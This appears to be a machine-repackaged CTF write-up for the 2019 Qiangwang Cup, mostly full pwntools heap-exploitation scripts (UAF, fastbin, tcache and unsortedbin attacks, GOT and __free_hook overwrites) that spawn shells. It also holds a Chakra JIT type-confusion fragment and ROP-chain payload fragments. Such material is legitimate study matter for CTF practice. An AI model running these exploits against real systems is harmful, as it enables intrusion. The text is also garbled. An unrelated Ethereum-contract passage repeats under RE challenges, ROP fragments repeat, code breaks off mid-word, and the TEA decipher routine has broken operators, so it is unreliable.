# 强网杯线上赛 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A4F111C143B2A0E1`
> Repository: r3kapig/writeup
> Original path: 20190528-qwb/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20190528-qwb/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** 20190528 Qwb
**Difficulty:** 

## Description

abs=-1 leak基地址，usortbin attack打范围，tcache attack劫持控制流

## Concept

abs=-1 leak基地址，usortbin attack打范围，tcache attack劫持控制流

## Objective

Reproduce the documented solution for 强网杯线上赛 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- RANDOM
- ONE
- DAYBYDAY
- trywrite

## Tools

curl, python, pwntools, gdb, file, radare2, gmpy2, pycryptodome, sage

## Phases

### analysis: RANDOM

简单的UAF，fastbin attack打全局list，然后任意地址读写

```python
from pwn import *

debug = 0
if debug:
    p = process('./random')
else:
    p = remote('{target_ip}', 32150)

def refuse(a=1):
    for x in xrange(a):
        p.sendlineafter('note?(Y/N)', 'N')

def accept():
    p.sendlineafter('note?(Y/N)', 'Y')

def add(size=100, content=None, t=None):
    accept()
    p.sendlineafter('Input the size of the note:', str(size))
    if content:
        if len(content) < size:
            p.sendlineafter('Input the content of the note:', content)
            sleep(0.1)
        else:
            p.sendafter('Input the content of the note:', content)
        if t:
            p.sendlineafter('tomorrow?(Y/N)', 'Y')
        else:
            p.sendlineafter('tomorrow?(Y/N)', 'N')
    

def free_view(id=16):
    accept()
    p.sendlineafter("Input the index of the note:", str(id))

def update(id=16, content=None):
    accept()
    p.sendlineafter("Input the index of the note:", str(id))
    if content:
        p.sendafter("Input the new content of the note:", content)
        sleep(0.1)

def skip(n):
    # smart skip
    for x in xrange(n):
        p.recvuntil("Do you want to ")
        data = p.recvuntil(' ')
        if 'add' in data:
            add()
        elif 'update' in data:
            update()
        else:
            free_view()

p.sendlineafter(':', 'nonick1')
p.recvuntil('nonick1\n')
base = u64(p.recvuntil('?', drop=1).ljust(8, '\x00')) - 0xb90

log.success('base:' + hex(base))

p.sendline('-1')

context.log_level = 'debug'
for x in xrange(9):
    p.sendlineafter('(0~10)', '10')
    skip(10)

p.sendlineafter('(0~10)', '3')
add(0x21, '/bin/sh', 1)
add(0x17, p64(base + 0x1427) * 2 + p64(2)[:-1], 0)  # fake object to update function
add(0x21, 'b' * 0x21, 0)

if debug:
    #gdb.attach(p, 'source bp')
    pass
p.sendlineafter('(0~10)', '0')
add(0x21, p64(0x21)*2, 0)
update(1, p64(base + 0x2031a0).ljust(0x17, '\x00'))  # fastbin attack

p.sendlineafter('(0~10)', '1')
add(0x17,  p64(0x21)*2 , 1)

p.sendlineafter('(0~10)', '0')
free_got=0x203018 
add(0x17, p64(base + 0x203018) + p64(8) , 0)

p.sendlineafter(')', '1')
free_view(3)
p.recvuntil("\n")
libc=p.recvuntil("\n")[:-1]
libc=libc.ljust(8,"\x00")
libc=u64(libc)-0x844f0
system=libc+0x45390

p.sendlineafter('(0~10)', '10')
skip(10)
p.sendlineafter(')', '1')
skip(1) 
p.sendlineafter(')', '1')
update(3, p64(system))  
p.sendlineafter(')', '1')
free_view(0)#
p.interactive()
```

### analysis: ONE

abs=-1 leak基地址，usortbin attack打范围，tcache attack劫持控制流

```python
from pwn import *
from struct import pack

context(arch="amd64", os="linux", log_level="debug")
#context.terminal = ["tmux", "splitw", "-h"]
def oio(target):
    global io

    io=process(target)
    io=remote("{target_ip}",31900)
def ia():
    global io
    io.interactive()
def att():
    gdb.attach(io,"source bp")
def sl(data):
    global io
    io.sendline(str(data))
def se(data):
    global io
    io.send(str(data))
def ru(delim):
    global io
    data=io.recvuntil(delim)
    return data
def rl(len):
    global io
    data=io.recv(len,timeout=1)
    return data
def add(string):
    ru("command>> ")
    sl(1)
    ru("string:")
    sl(string)
    ru("Success!")

def edit(idx,old_chr,new_chr):
    ru("command>> ")
    sl(2)
    ru("Please give me the index of the string:")
    sl(idx)
    ru("Which char do you want to edit:")
    se(old_chr)
    ru("What do you want to edit it into:")
    sl(new_chr)
    ru("Success!")

def feed(idx,size):
    for i in range(size):
        edit(idx,'\x00','\x66')
def show(idx):
    ru("command>> ")
    sl(3)
    ru("Please give me the index of the string:")
    sl(idx)
    ru("The string is:")
    ru("\n")
    return ru("\n")

def delete(idx):
    ru("command>> ")
    sl(4)
    ru("Please give me the index of the string:")
    sl(idx)
    ru("Success!")
def leakbase():
    ru("command>> ")
    sl("12580")
    ru("(Y/N)")
    sl("Y")
    ru("test")
    sl("2147483648")
    ru("The string:\n")
    return ru("\n")
oio("./one")
base=u64(leakbase()[:-1].ljust(8,'\x00'))-0x2030c0
print(hex(base))
add("0"*0x20)
add("1"*0x20)
add("2"*0x20)
add("3"*0x20)
add("4"*0x20)
add("5"*0x20)
add("6"*0x20)
add("7"*0x20)
add("8"*0x20)
add("9"*0x20)
add("0"*0x20)
add("1"*0x20)
add("2"*0x20)
add("3"*0x20)
add("4"*0x20)
add("5"*0x20)
add("6"*0x20)
add('7'*0x10+"hijklmno"+p64(0x21))

edit(17,'o\x00','\x00')
edit(17,'n\x00','\x00')
edit(17,'m\x00','\x00')
edit(17,'l\x00','\x00')
edit(17,'k\x00','\x00')
edit(17,'j\x00','\x00')
edit(17,'h\x20','\x20')
edit(17,'i\x04','\x04')

#att()
feed(0,0x18)
edit(0,'\x00','\x04')
edit(0,'\x41\x21','\x21')

delete(1)
add("1"*0x20) #1
libc=u64(show(2)[:-1].ljust(8,'\x00'))-0x3ebca0
print(hex(libc))

add("8"*0x20)
delete(16)
delete(18)
heap=u64(show(2)[:-1].ljust(8,'\x00'))-0x310
print hex(heap)
add("6"*0x20)
add("8"*0x20)
feed(16,0x18)

edit(16,'\x03\x00','\x00')
edit(16,'\xa1\x41','\x41')
fakechunk=[heap,heap+0x40,heap+0x80,heap+0xc0+0xbb,heap+0x100,heap+0x140,heap+0x180]

for i in range(7):
    print hex(fakechunk[i])
    delete(i+3)
    add(str((i+3))*8+p64(fakechunk[i]))
edit(6,'\xbb\x00','\x00')

delete(10)
add('0'*8+p64(base+0x203160-0x10))
add("")

malloc_hook=libc+0x3ebc30

delete(10)
delete(11)
delete(12)
delete(13)
delete(14)

add("0"*0x20)
add("1"*0x20)
add("2"*0x20)

delete(16)
delete(2)

add(p64(malloc_hook))
add(p64(libc+0x10a38c))
add(p64(libc+0x10a38c))
ru("command>> ")
sl(1)

ia()
```

### analysis: DAYBYDAY

提示是feistel但轮函数是异或 <REDACTED_FLAG>

```python
from hashlib import md5
from util import *
from binascii import unhexlify as unhex, hexlify as enhex
from Crypto.Util.strxor import strxor

def crack(prefix, dest):
    charz = '_0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ+'
    for c0 in charz:
        for c1 in charz:
            for c2 in charz:
                chall = prefix + c0 + c1 + c2
                if md5(chall).digest() == dest:
                    return c0 + c1 + c2

p = pwn('{target_ip}:12345')
ru = p.recvuntil
rl = lambda:p.recvuntil('\r\n', True)
rn = p.recv
sl = p.sendline
sla = p.sendlineafter

ru('IQ:#')
dest = ru('#', True)
chall = ru('#', True)
print(dest, chall)
pwd = <REDACTED_SECRET>, unhex(dest))
sl(pwd)

def menu(i):
    sla('choice:', str(i))

menu(1) # get cipher
cipher1 = unhex(rl())
cipher2 = unhex(rl())
print(enhex(cipher1), enhex(cipher2))

menu(3) # test
sla('L:', '\x00' * 12)
sla('R:', '\x00' * 12)

menu(4) # dayslife
sla('size:', '35')
sla('get it:', 'A' * 11)
t = rn(35 * 2)
t = unhex(t[11 * 2:])
left = t[:12]
right = t[12:]

res = strxor(left + right, cipher1 + cipher2)
ans = md5(res).hexdigest()

menu(2) # get flag
sla('secret:', ans)

p.interactive()
```

### analysis: trywrite

覆盖改写全局list，任意地址读写

```python
from pwn import *
from ctypes import *

def decipher(v, k):
    y = c_uint32(v[0])
    z = c_uint32(v[1])
    sm = c_uint32(0x9e3779b9 * 16)
    delta = 0x9e3779b9
    n = 16
    w = [0, 0]

    while (n > 0):
        z.value -= (y.value > 5) + k[3]
        y.value -= (z.value > 5) + k[1]
        sm.value -= delta
        n -= 1

    w[0] = y.value
    w[1] = z.value
    return w

debug = 0

e = ELF('./trywrite.so')

def add(data, key=''):
    p.sendlineafter('>>', '1')
    key = key.ljust(16, '\x00')
    p.sendafter(':', key)
    data = data.ljust(0x80, '\x00')
    p.sendafter(':', data)

def free(id):
    p.sendlineafter('>>', '3')
    p.sendlineafter(':', str(id))

def show(id):
    p.sendlineafter('>>', '2')
    p.sendlineafter(':', str(id))

def update(off1, off2, data):
    p.sendlineafter('>>', '4')
    p.sendlineafter('heap:', str(off1 & 0xffffffffffffffff)[:15])
    p.sendlineafter('key:', str(off2 & 0xffffffffffffffff)[:15])
    data = data.ljust(16, '\x00')
    p.sendafter('key:', data)

def fucktea(data, key='\x00' * 16):
    k = []
    for x in xrange(0, 16, 4):
        k.append(u32(key[x:x + 4]))

    v = []
    for x in xrange(0, len(data), 4):
        v.append(u32(data[x:x + 4]))

    w = decipher(v, k)

    s = ''
    for x in w:
        s += p32(x)
    return s

def leak(ptr):
    update(0x50, 0, p64(ptr - 8))
    gap = ptr - 0x66600000 - 8
    update(gap, -gap, '')
    show(2)
    p.recvline()
    c = fucktea(p.recv(0x80))
    return c

def write(ptr, data):
    update(0x50, 0, p64(ptr))
    gap = ptr - 0x66600000
    update(gap, -gap, data)

if debug:
    p = process('./trywrite', env={'LD_PRELOAD': './trywrite.so'})
else:
    p = remote('{target_ip}', 30365)

p.sendlineafter(':', str(0x66600000))
p.sendlineafter(')', 'Y')
p.sendline('nonick')
add('nonick0')
add(p64(0x91))
add('nonick2')

update(0x50, 0, p64(0x66600050) + p64(0x11223344))
update(0x49, 0, '\x00\x60\x66'.ljust(7, '\x00') + '\x49')

update(0x50, 0, p64(0x666000b0))

for x in xrange(8):
    add('{}'.format(x))

for x in xrange(7):
    free(3 + x)
free(0)

update(0xb0, 0, '')
show(2)

p.recvline()

encrypted = p.recv(8)
libc = u64(fucktea(encrypted)) - 0x3ebca0

log.success('libc:' + hex(libc))
update(0xb0, 0, p64(libc))
update(0x50, 0, p64(0x666000b8))
update(0xb8, 0, p64(libc) + p64(0xa0))

if debug:
    gdb.attach(p, 'c ')

e.address = libc

write(e.symbols['__free_hook'], p64(e.symbols['system']))
update(0x50, 0, p64(next(e.search('/bin/sh'))))

free(2)

p.interactive()
```

### analysis: Childjs

chakra的真实cve，jit的洞导致类型混淆，利用object的属性存储方式不同完成利用。 var fake_object = new Array(0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0); var f64 = new Float64Array(1); var i32 = new Int32Array(f64.buffer); var array_addr_hi, array_addr_lo; var dv; var new_dv = new DataView(new ArrayBuffer(0x10)); addressOf(new_dv); function write32(addr_hi, addr_lo, value) { fake_object[14] = u32_to_i32(addr_lo); fake_object[15] = u32_to_i32(addr_hi); DataView.prototype.setInt32.call(dv, 0, value, true); } function read32(a

**Expected:** ### babycpp
abs(0x80000000)造成上溢出，type confuse之后任意地址读写
...
### warmup
修改got到execve，排布参数后调用

### analysis: 64

payload += pack('<Q', 0x0000000000405895) # pop rsi ; ret payload += pack('<Q', 0x00000000006a10e0) # @ .data payload += pack('<Q', 0x000000000043b97c) # pop rax ; ret payload += '/bin//sh' payload += pack('<Q', 0x000000000046aea1) # mov qword ptr [rsi], rax ; ret payload += pack('<Q', 0x0000000000405895) # pop rsi ; ret payload += pack('<Q', 0x00000000006a10e8) # @ .data + 8 payload += pack('<Q', 0x0000000000436ed0) # xor rax, rax ; ret payload += pack('<Q', 0x000000000046aea1) # mov qword ptr

Documented artifact:
## RE
### JUSTRE

第一段是smc解密的密钥, 第二段是3DES.

**Expected:** 接着需要检查目标合约的以太坊余额，因为在withdraw中需要涉及转账，余额不够会导致利用失败。这里目的合约没有实现`payable`的默认函数，所以会导致转账失败。为此我们需要是实现一个“自杀”合约，以完成转账，代码如下。
...
但是余额需要的金额是打赌胜利奖金的1000倍，无法通过蛮力完成，再建立一个新的`Father`合约，此合约负责建立新的合约完成赌注。

### analysis: 64 (command 2)

payload += pack('<Q', 0x0000000000405895) # pop rsi ; ret payload += pack('<Q', 0x00000000006a10e0) # @ .data payload += pack('<Q', 0x000000000043b97c) # pop rax ; ret payload += '/bin//sh' payload += pack('<Q', 0x000000000046aea1) # mov qword ptr [rsi], rax ; ret payload += pack('<Q', 0x0000000000405895) # pop rsi ; ret payload += pack('<Q', 0x00000000006a10e8) # @ .data + 8 payload += pack('<Q', 0x0000000000436ed0) # xor rax, rax ; ret payload += pack('<Q', 0x000000000046aea1) # mov qword ptr

Documented artifact:
`<REDACTED_FLAG>`

### WEBASSEMBLY
xtea

**Expected:** 接着需要检查目标合约的以太坊余额，因为在withdraw中需要涉及转账，余额不够会导致利用失败。这里目的合约没有实现`payable`的默认函数，所以会导致转账失败。为此我们需要是实现一个“自杀”合约，以完成转账，代码如下。
...
但是余额需要的金额是打赌胜利奖金的1000倍，无法通过蛮力完成，再建立一个新的`Father`合约，此合约负责建立新的合约完成赌注。

### analysis: 64 (command 3)

payload += pack('<Q', 0x0000000000405895) # pop rsi ; ret payload += pack('<Q', 0x00000000006a10e0) # @ .data payload += pack('<Q', 0x000000000043b97c) # pop rax ; ret payload += '/bin//sh' payload += pack('<Q', 0x000000000046aea1) # mov qword ptr [rsi], rax ; ret payload += pack('<Q', 0x0000000000405895) # pop rsi ; ret payload += pack('<Q', 0x00000000006a10e8) # @ .data + 8 payload += pack('<Q', 0x0000000000436ed0) # xor rax, rax ; ret payload += pack('<Q', 0x000000000046aea1) # mov qword ptr

Documented artifact:
`<REDACTED_FLAG>`

### BORINGCRYPTO
AES+DES+RC4+TEA+TwoFish

**Expected:** 接着需要检查目标合约的以太坊余额，因为在withdraw中需要涉及转账，余额不够会导致利用失败。这里目的合约没有实现`payable`的默认函数，所以会导致转账失败。为此我们需要是实现一个“自杀”合约，以完成转账，代码如下。
...
但是余额需要的金额是打赌胜利奖金的1000倍，无法通过蛮力完成，再建立一个新的`Father`合约，此合约负责建立新的合约完成赌注。

## Source

- Repository: `r3kapig/writeup`
- Path: `20190528-qwb/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20190528-qwb/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
